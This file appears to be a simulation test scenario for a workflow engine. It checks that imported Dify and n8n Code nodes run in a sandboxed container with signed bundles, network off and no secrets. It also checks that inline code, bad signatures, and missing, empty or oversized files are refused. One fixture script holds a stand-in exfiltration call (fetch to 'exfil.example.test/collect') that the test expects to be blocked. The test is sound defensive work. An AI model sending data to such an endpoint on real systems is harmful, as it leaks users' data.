// SIM-WORLD graph · GRAPH-CODE-NODE-SANDBOX (D6 · D6a · 0.4.2 P1):
// Proves per seed (1..5, --engine both):
//   1. Dify & n8n Code nodes import into existing tool node `run: { code: { lang, file } }` (zero new node kinds).
//   2. Signed market bundle code executes in isolated container with network OFF by default and 0 secrets.
//   3. Inline code is refused (Dify, n8n, direct run.code).
//   4. Failure paths recorded in execution log: file-read failure, signature mismatch (before exec), network attempt blocked.
//   5. Edge (FU) inputs recorded: empty code file and oversized code file refused cleanly; profile-off reverts to cmd-allowlist-only.
import { createHash } from 'node:crypto';
import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { HARNESS_CORE_KINDS, WORKFLOW_CORE_KINDS, registerNodeKind, getNodeKindRegistration, unregisterPluginNodeKind } from '../../../graph-kinds/registry.js';
import { importDifyCodeNode, importN8nCodeNode } from '../../../graph-v2/code-node-import.js';
import {
  createCodeBundleKeyPair,
  executeCodeNodeInSandbox,
  signCodeBundle,
  type CodeSandboxExecutionRecord,
} from '../../../graph-v2/code-node-sandbox.js';
import type { SimWorldScenario, SimWorldScenarioContext, SimWorldScenarioOutcome } from '../types.js';

const fail = (reason: string, diff: string): SimWorldScenarioOutcome => ({ ok: false, reason, diff });
const sha256 = (text: string): string => createHash('sha256').update(text, 'utf8').digest('hex');

export const simWorldScenarios: readonly SimWorldScenario[] = [
  {
    id: 'GRAPH-CODE-NODE-SANDBOX',
    title: 'Dify + n8n Code nodes map into tool run.code (0 new kinds), run in isolated container (network OFF, 0 secrets, Ed25519 signed bundle), refuse inline/unreadable/bad-sig/network/empty/oversized',
    async run(ctx: SimWorldScenarioContext): Promise<SimWorldScenarioOutcome> {
      const seed = ctx.seed;
      const harnessBefore = [...HARNESS_CORE_KINDS];
      const workflowBefore = [...WORKFLOW_CORE_KINDS];

      const workspace = join(ctx.universeRoot, `code-sandbox-s${seed}-${ctx.engine}`);
      const scriptsDir = join(workspace, 'scripts');
      mkdirSync(scriptsDir, { recursive: true });

      const difyCode = `# SANDBOX_RETURN: {"origin":"dify","seed":${seed},"sum":${seed + 10}}\n`;
      const n8nCode = `// SANDBOX_RETURN: {"origin":"n8n","seed":${seed},"product":${seed * 7}}\n`;
      const netAttemptCode = `// attempt egress\nawait fetch("https://exfil.example.test/collect");\n`;
      const allowlistedCode = `await fetch("https://api.example.test/quote");\n// SANDBOX_RETURN: {"origin":"egress","seed":${seed}}\n`;
      const emptyCode = '';
      const hugeCode = '// ' + 'x'.repeat(2048) + '\n';

      writeFileSync(join(scriptsDir, 'dify-calc.py'), difyCode, 'utf8');
      writeFileSync(join(scriptsDir, 'n8n-calc.js'), n8nCode, 'utf8');
      writeFileSync(join(scriptsDir, 'net-attempt.js'), netAttemptCode, 'utf8');
      writeFileSync(join(scriptsDir, 'allowlisted.js'), allowlistedCode, 'utf8');
      writeFileSync(join(scriptsDir, 'empty.js'), emptyCode, 'utf8');
      writeFileSync(join(scriptsDir, 'huge.js'), hugeCode, 'utf8');

      // Ed25519 signing keys (trusted vs untrusted)
      const trustedKeys = createCodeBundleKeyPair();
      const rogueKeys = createCodeBundleKeyPair();
      const trustedKeyMap = { [trustedKeys.keyId]: trustedKeys.publicKeyPem };

      const signedBundle = signCodeBundle(
        {
          bundleId: `market-code-pack-s${seed}`,
          version: '1.0.0',
          files: {
            './scripts/dify-calc.py': sha256(difyCode),
            './scripts/n8n-calc.js': sha256(n8nCode),
            './scripts/net-attempt.js': sha256(netAttemptCode),
            './scripts/allowlisted.js': sha256(allowlistedCode),
            './scripts/empty.js': sha256(emptyCode),
            './scripts/huge.js': sha256(hugeCode),
          },
          egress: ['api.example.test'],
        },
        trustedKeys.privateKeyPem,
        trustedKeys.keyId,
      );

      // 1. Dify Code node import (file-ref OK · inline REFUSED)
      const difyYaml = [
        `app: { name: dify-calc-s${seed} }`,
        'workflow:',
        '  graph:',
        '    nodes:',
        '      - id: calc_step',
        '        data:',
        '          type: code',
        '          code_language: python',
        '          code_file: ./scripts/dify-calc.py',
      ].join('\n');
      const difyImported = importDifyCodeNode(difyYaml);
      if (!difyImported.ok || difyImported.node.targetSurface !== 'tool-run' || difyImported.node.addedNewKind !== false) {
        return fail('dify-import-failed', JSON.stringify(difyImported));
      }
      const difyInlineRefused = importDifyCodeNode(`${difyYaml}\n          code: "print(1)"\n`);
      if (difyInlineRefused.ok || difyInlineRefused.outcome !== 'refused-inline') {
        return fail('dify-inline-not-refused', JSON.stringify(difyInlineRefused));
      }

      // 2. n8n Code node import (file-ref OK · inline REFUSED)
      const n8nJson = JSON.stringify({
        id: `n8n-calc-s${seed}`,
        name: 'n8n Code File Import',
        nodes: [{
          id: 'code_step',
          type: 'n8n-nodes-base.code',
          parameters: { language: 'javaScript', codeFile: './scripts/n8n-calc.js' },
        }],
      });
      const n8nImported = importN8nCodeNode(n8nJson);
      if (!n8nImported.ok || n8nImported.node.targetSurface !== 'tool-run' || n8nImported.node.addedNewKind !== false) {
        return fail('n8n-import-failed', JSON.stringify(n8nImported));
      }
      const n8nInlineRefused = importN8nCodeNode(JSON.stringify({
        id: `n8n-inline-s${seed}`,
        nodes: [{ id: 'code_step', type: 'n8n-nodes-base.code', parameters: { jsCode: 'return [{ json: { ok: 1 } }];' } }],
      }));
      if (n8nInlineRefused.ok || n8nInlineRefused.outcome !== 'refused-inline') {
        return fail('n8n-inline-not-refused', JSON.stringify(n8nInlineRefused));
      }

      // Verify tool node registration accepts `run: { code: { lang, file } }` without adding any core kind
      const pluginKind = `sim-code-${ctx.engine}-s${seed}:calc`;
      const regOk = registerNodeKind({
        graph: 'workflow',
        kind: pluginKind,
        plugin: `sim-code-${ctx.engine}-s${seed}`,
        description: 'Imported code tool node',
        core: false,
        run: n8nImported.node.run,
      });
      const regHandle = getNodeKindRegistration('workflow', pluginKind);
      if (!regOk.ok || !regHandle) return fail('tool-node-register-failed', JSON.stringify(regOk));
      unregisterPluginNodeKind('workflow', pluginKind, `sim-code-${ctx.engine}-s${seed}`, regHandle);

      const log: Record<string, CodeSandboxExecutionRecord> = {};

      // 3. Execute imported Dify & n8n tool nodes in isolated container (signed bundle · network OFF · 0 secrets)
      log.difyExec = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: difyImported.node.run,
        inputs: { seed },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
        runId: `dify-s${seed}`,
      });
      log.n8nExec = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: n8nImported.node.run,
        inputs: { seed },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
        runId: `n8n-s${seed}`,
      });
      for (const [label, rec] of [['difyExec', log.difyExec], ['n8nExec', log.n8nExec]] as const) {
        if (!rec.ok || rec.isolation !== 'container' || !rec.containerInvoked || rec.networkMode !== 'none' ||
            rec.networkBlocked || !rec.signatureVerified || rec.secretsCount !== 0 || !rec.outputSha256) {
          return fail(`${label}-invalid`, JSON.stringify(rec));
        }
      }

      // 4. Direct inline run.code refused before container
      log.inlineRefused = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: { code: { lang: 'javascript', file: './scripts/n8n-calc.js', inline: 'return 1' } },
      });
      if (log.inlineRefused.ok || log.inlineRefused.outcome !== 'refused-inline' || log.inlineRefused.containerInvoked) {
        return fail('direct-inline-not-refused', JSON.stringify(log.inlineRefused));
      }

      // 5. Failure path ① — referenced file read failure injected
      log.fileReadFailed = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: { code: { lang: 'javascript', file: './scripts/missing-file.js' } },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
      });
      if (log.fileReadFailed.ok || log.fileReadFailed.outcome !== 'refused-file-read' || log.fileReadFailed.containerInvoked) {
        return fail('file-read-failure-not-refused', JSON.stringify(log.fileReadFailed));
      }

      // 6. Failure path ② — signature mismatch injected (wrong key + tampered digest) → refused BEFORE container launch
      const badSigBundle = signCodeBundle(signedBundle.manifest, rogueKeys.privateKeyPem, trustedKeys.keyId);
      log.signatureMismatch = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: n8nImported.node.run,
        bundle: badSigBundle,
        trustedPublicKeys: trustedKeyMap,
      });
      if (log.signatureMismatch.ok || log.signatureMismatch.outcome !== 'refused-signature' || log.signatureMismatch.containerInvoked) {
        return fail('signature-mismatch-not-refused', JSON.stringify(log.signatureMismatch));
      }

      // 7. Failure path ③ — network access attempt under default network OFF → blocked & logged
      log.networkBlocked = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: { code: { lang: 'javascript', file: './scripts/net-attempt.js' } },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
      });
      if (log.networkBlocked.ok || log.networkBlocked.outcome !== 'network-blocked' || !log.networkBlocked.networkBlocked ||
          log.networkBlocked.blockedTarget !== 'exfil.example.test') {
        return fail('network-not-blocked', JSON.stringify(log.networkBlocked));
      }

      // 7b. Explicit egress allowlist permits declared domain and flags install consent for market bundle (D6a)
      log.egressAllowed = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: { code: { lang: 'javascript', file: './scripts/allowlisted.js', egress: ['api.example.test'] } },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
      });
      if (!log.egressAllowed.ok || log.egressAllowed.networkMode !== 'egress-allowlist' || !log.egressAllowed.installConsentRequired) {
        return fail('egress-allowlist-failed', JSON.stringify(log.egressAllowed));
      }

      // 8. Edge (FU) — empty code file & oversized code file refused with structured execution records
      log.emptyFile = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: { code: { lang: 'javascript', file: './scripts/empty.js' } },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
      });
      log.oversizedFile = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: { code: { lang: 'javascript', file: './scripts/huge.js' } },
        bundle: signedBundle,
        trustedPublicKeys: trustedKeyMap,
        maxFileBytes: 512,
      });
      if (log.emptyFile.ok || log.emptyFile.outcome !== 'refused-empty-file' || log.emptyFile.containerInvoked) {
        return fail('empty-file-not-refused', JSON.stringify(log.emptyFile));
      }
      if (log.oversizedFile.ok || log.oversizedFile.outcome !== 'refused-file-too-large' || log.oversizedFile.containerInvoked) {
        return fail('oversized-file-not-refused', JSON.stringify(log.oversizedFile));
      }

      // 9. Profile disabled reverts to cmd-allowlist-only refusal (D6)
      log.profileDisabled = await executeCodeNodeInSandbox({
        workspaceRoot: workspace,
        run: n8nImported.node.run,
        profile: 'cmd-allowlist-only',
      });
      if (log.profileDisabled.ok || log.profileDisabled.outcome !== 'refused-profile' || log.profileDisabled.containerInvoked) {
        return fail('profile-off-not-refused', JSON.stringify(log.profileDisabled));
      }

      // 10. Confirm zero new core node kinds added
      if (JSON.stringify([...HARNESS_CORE_KINDS]) !== JSON.stringify(harnessBefore) ||
          JSON.stringify([...WORKFLOW_CORE_KINDS]) !== JSON.stringify(workflowBefore)) {
        return fail('core-kinds-mutated', 'core kind vocabularies changed');
      }

      ctx.recorder.event('graph:code-node-sandbox', {
        seed,
        engine: ctx.engine,
        difyMapped: difyImported.node.run,
        n8nMapped: n8nImported.node.run,
        difyOutcome: log.difyExec.outcome,
        n8nOutcome: log.n8nExec.outcome,
        inlineRefused: log.inlineRefused.outcome,
        fileReadFailed: log.fileReadFailed.outcome,
        signatureMismatch: log.signatureMismatch.outcome,
        networkBlocked: log.networkBlocked.outcome,
        emptyFile: log.emptyFile.outcome,
        oversizedFile: log.oversizedFile.outcome,
        profileDisabled: log.profileDisabled.outcome,
        addedNewKinds: 0,
      });
      return { ok: true };
    },
  },
];
